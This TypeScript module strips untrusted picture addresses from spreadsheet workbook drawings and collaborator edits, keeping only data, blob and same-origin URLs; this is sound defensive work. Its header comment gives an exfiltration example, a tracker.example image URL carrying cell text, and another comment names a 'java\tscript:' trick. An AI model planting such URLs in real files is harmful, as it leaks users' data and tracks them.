/**
 * Picture addresses from workbook data (=IMAGE() sources, drawings, linked
 * pictures) are untrusted: loading `http://tracker.example/?d=<cell text>`
 * would send data to whoever wrote the workbook, and tell them when and where
 * it was opened. The app loads only pictures it already has: embedded data,
 * blobs it made, and files on its own origin. (The page's CSP says the same:
 * server/csp.mjs.)
 */

const DATA_IMAGE = /^data:image\/(?:png|jpe?g|gif|webp|bmp|avif|x-icon|svg\+xml)[;,]/i

/** The origin of this page or worker, if there is one (none in Node tests). */
function ownOrigin(): string | null {
  try {
    return typeof location !== 'undefined' && /^https?:$/.test(location.protocol) ? location.origin : null
  } catch {
    return null
  }
}

/** Whether a picture address is embedded data, a blob, or on the app's own origin. */
export function isLocalPictureUrl(value: unknown): value is string {
  if (typeof value !== 'string') return false
  const text = value.trim()
  if (!text) return false
  if (DATA_IMAGE.test(text) || /^blob:/i.test(text)) return true
  // Browsers drop tabs and line breaks inside URLs ("java\tscript:"), so none are accepted here.
  if (/[\u0000-\u0020\u007f\\]/.test(text)) return false
  // A path on this origin: "/x.png", "./x.png", "x.png" (no scheme, not protocol-relative).
  if (!/^[a-z][a-z0-9+.-]*:/i.test(text) && !text.startsWith('//')) return true
  const origin = ownOrigin()
  if (!origin) return false
  try {
    return new URL(text).origin === origin
  } catch {
    return false
  }
}

const isRecord = (value: unknown): value is Record<string, unknown> => !!value && typeof value === 'object' && !Array.isArray(value)

/** A drawing whose picture is a URL the app should not load gets an empty source (it shows as a blank picture). */
function fixDrawing(drawing: Record<string, unknown>): boolean {
  if (typeof drawing.source !== 'string' || !drawing.source) return false
  // BASE64 pictures are raw base64 the app wraps in a data: address itself; UUIDs name stored images.
  if (drawing.imageSourceType === 'BASE64' || drawing.imageSourceType === 'UUID') return false
  if (isLocalPictureUrl(drawing.source)) return false
  drawing.source = ''
  return true
}

const DRAWING_RESOURCE = 'SHEET_DRAWING_PLUGIN'

/**
 * Fixes, in place, picture drawings in a workbook snapshot that point at other
 * sites. Returns how many were changed.
 */
export function sanitizeDrawingSources(workbook: unknown): number {
  if (!isRecord(workbook) || !Array.isArray(workbook.resources)) return 0
  let changed = 0
  for (const resource of workbook.resources) {
    if (!isRecord(resource) || resource.name !== DRAWING_RESOURCE || typeof resource.data !== 'string' || !resource.data) continue
    let parsed: unknown
    try {
      parsed = JSON.parse(resource.data)
    } catch {
      continue
    }
    let here = 0
    if (isRecord(parsed)) {
      for (const sheet of Object.values(parsed)) {
        const data = isRecord(sheet) ? sheet.data : null
        if (!isRecord(data)) continue
        for (const drawing of Object.values(data)) if (isRecord(drawing) && fixDrawing(drawing)) here++
      }
    }
    if (here) {
      resource.data = JSON.stringify(parsed)
      changed += here
    }
  }
  return changed
}

/** Fixes, in place, picture drawings anywhere in a collaborator's mutation parameters. */
export function sanitizeDrawingsDeep<T>(value: T, depth = 10): T {
  if (depth <= 0 || !value || typeof value !== 'object') return value
  if (Array.isArray(value)) {
    for (const item of value) sanitizeDrawingsDeep(item, depth - 1)
    return value
  }
  const record = value as Record<string, unknown>
  if ('imageSourceType' in record || 'drawingType' in record) fixDrawing(record)
  for (const item of Object.values(record)) sanitizeDrawingsDeep(item, depth - 1)
  return value
}
